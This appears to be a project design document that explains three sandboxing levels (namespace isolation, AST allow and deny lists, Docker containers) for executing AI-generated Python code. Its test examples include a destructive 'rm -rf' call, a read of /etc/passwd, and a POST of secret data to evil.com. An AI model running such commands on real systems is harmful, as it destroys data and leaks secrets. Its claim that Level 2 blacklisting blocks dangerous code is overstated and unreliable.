# Sandbox Implementation Summary

## Quick Answer: How is Sandboxing Implemented?

### Current Implementation (Level 1)

**File**: `src/code_executor.py` (line 61-65)

```python
# Create restricted namespace
exec_globals = {"df": dataframe}

# Execute code
exec(code, exec_globals)
```

**What this does**:
- Creates a NEW global namespace with only `df`
- Code cannot access main program variables
- Code CAN still import any module and do anything

**Security Level**: LOW (namespace isolation only)

---

## Three Levels Explained

### Level 1: Namespace Isolation (CURRENT)

```python
exec_globals = {"df": dataframe}
exec(code, exec_globals)
```

**Blocks**:
- Access to project variables

**Does NOT block**:
- import os
- import subprocess  
- open()
- eval()

**Speed**: Very fast (~1ms)
**Use**: Development only

---

### Level 2: Import Whitelist + Function Blacklist (NEW)

```python
# Step 1: Parse code into AST
tree = ast.parse(code)

# Step 2: Check every import
for node in ast.walk(tree):
    if isinstance(node, ast.Import):
        if module not in ALLOWED_IMPORTS:
            raise SecurityError()

# Step 3: Check every function call
    if function in BLACKLISTED_FUNCTIONS:
        raise SecurityError()

# Step 4: Execute with restricted builtins
safe_globals = {
    'df': dataframe,
    '__builtins__': {...}  # Only safe functions
}
exec(code, safe_globals)
```

**Blocks**:
- Dangerous imports (os, subprocess)
- Dangerous functions (eval, exec, open)
- File system access
- System commands

**Does NOT block**:
- Infinite loops
- Memory bombs
- Resource exhaustion

**Speed**: Fast (~2ms)
**Use**: Trusted AI models in production

---

### Level 3: Docker Container (COMPLETE ISOLATION)

```python
# 1. Create temp directory
tmpdir = create_temp()
save_df_to_csv(df, tmpdir)
save_code_to_file(code, tmpdir)

# 2. Run in Docker container
container = docker.run(
    image="python:3.11-slim",
    volumes={tmpdir: '/workspace'},
    
    # Security features:
    network_disabled=True,     # No internet
    mem_limit="512m",          # RAM limit
    cpu_quota=100000,          # CPU limit
    timeout=30,                # Kill after 30s
    read_only=True,            # No file writes
    remove=True                # Auto cleanup
)

# 3. Get results
output = container.logs()
copy_files_back(tmpdir, output_dir)
```

**Blocks EVERYTHING**:
- Even malicious code is safe
- Process isolation
- No access to host system
- Resource limits enforced
- Network disabled
- Automatic cleanup

**Speed**: Slower (~100-500ms)
**Use**: Production with any code

---

## Visual Comparison

```
LEVEL 1 (Current)
=================
┌──────────────────────┐
│  Python Process      │
│  ┌────────────────┐  │
│  │ exec(code)     │  │
│  │ globals={'df'} │  │
│  └────────────────┘  │
└──────────────────────┘
Same process, limited namespace

LEVEL 2 (Safe)
==============
┌──────────────────────┐
│  Python Process      │
│  ┌────────────────┐  │
│  │ Validate AST   │  │
│  │ Check imports  │  │
│  │ Check functions│  │
│  │ exec(code)     │  │
│  └────────────────┘  │
└──────────────────────┘
Same process, pre-validated

LEVEL 3 (Docker)
================
┌────────────────────────────┐
│  Host System               │
│  ┌──────────────────────┐  │
│  │  Docker Container    │  │
│  │  ┌────────────────┐  │  │
│  │  │ Python Process │  │  │
│  │  │ exec(code)     │  │  │
│  │  └────────────────┘  │  │
│  │  - No network      │  │  │
│  │  - Limited CPU/RAM │  │  │
│  │  - Isolated FS     │  │  │
│  └──────────────────────┘  │
└────────────────────────────┘
Separate container, full isolation
```

---

## Code Examples

### Dangerous Code Test

```python
dangerous_code = """
<execute_python>
import os
os.system("rm -rf /important_files")
</execute_python>
"""
```

**Level 1 Result**: EXECUTES (DANGEROUS!)
**Level 2 Result**: BLOCKED (Import 'os' not allowed)
**Level 3 Result**: SAFE (Only affects container)

---

### File System Access

```python
dangerous_code = """
<execute_python>
with open('/etc/passwd', 'r') as f:
    secrets = f.read()
</execute_python>
"""
```

**Level 1 Result**: READS FILE (DANGEROUS!)
**Level 2 Result**: BLOCKED (Function 'open' blacklisted)
**Level 3 Result**: SAFE (Container has own filesystem)

---

### Network Access

```python
dangerous_code = """
<execute_python>
import requests
requests.post('evil.com', data=secret_data)
</execute_python>
"""
```

**Level 1 Result**: SENDS DATA (DANGEROUS!)
**Level 2 Result**: BLOCKED (Import 'requests' not allowed)
**Level 3 Result**: SAFE (Network disabled)

---

## Implementation Details

### How exec() Works

```python
# Normal exec() uses current globals
exec("print(api_key)")  # Can see api_key!

# Our exec() uses custom globals
exec("print(api_key)", {"df": dataframe})  # Cannot see api_key!
# NameError: name 'api_key' is not defined
```

**BUT**: Code can still do anything else
```python
exec("import os; os.system('ls')", {"df": df})  # This works!
```

---

### How AST Validation Works

```python
import ast

code = "import os; os.system('ls')"
tree = ast.parse(code)

# Walk through all nodes
for node in ast.walk(tree):
    if isinstance(node, ast.Import):
        print(f"Found import: {node.names[0].name}")
        # Check against whitelist
        if node.names[0].name not in ALLOWED:
            raise SecurityError("Import not allowed")
```

---

### How Docker Isolation Works

```bash
# Docker creates a completely separate environment

# 1. New process space (container cannot see host processes)
# 2. New network namespace (container has no network)
# 3. New filesystem (container has its own /tmp, /var, etc)
# 4. Resource limits (cgroups limit CPU/RAM)
# 5. Capabilities dropped (no root powers)
```

---

## Which Should You Use?

### Development (Local testing)
**Use Level 1** - Fast and simple
```python
from src.code_executor import CodeExecutor
```

### Internal Tools (Trusted AI)
**Use Level 2** - Good balance
```python
from src.code_executor_safe import SafeCodeExecutor
```

### Production (Public/Untrusted)
**Use Level 3** - Maximum security
```python
from src.code_executor_docker import DockerCodeExecutor
```

---

## Migration Guide

To upgrade security level, change ONE line:

```python
# In src/workflow.py, line ~15

# Current (Level 1)
from src.code_executor import CodeExecutor

# Upgrade to Level 2
from src.code_executor_safe import SafeCodeExecutor as CodeExecutor

# Upgrade to Level 3
from src.code_executor_docker import DockerCodeExecutor as CodeExecutor
```

Everything else stays the same!

---

## Summary

**Question**: How is sandboxing implemented?

**Answer**: 
1. **Basic**: New namespace with `exec(code, {'df': df})`
2. **Safe**: AST validation + whitelist/blacklist
3. **Complete**: Docker container isolation

**Current Project**: Level 1 (sufficient for trusted AI)

**For Production**: Upgrade to Level 3

**Read More**: `docs/CODE_EXECUTION_SECURITY.md`

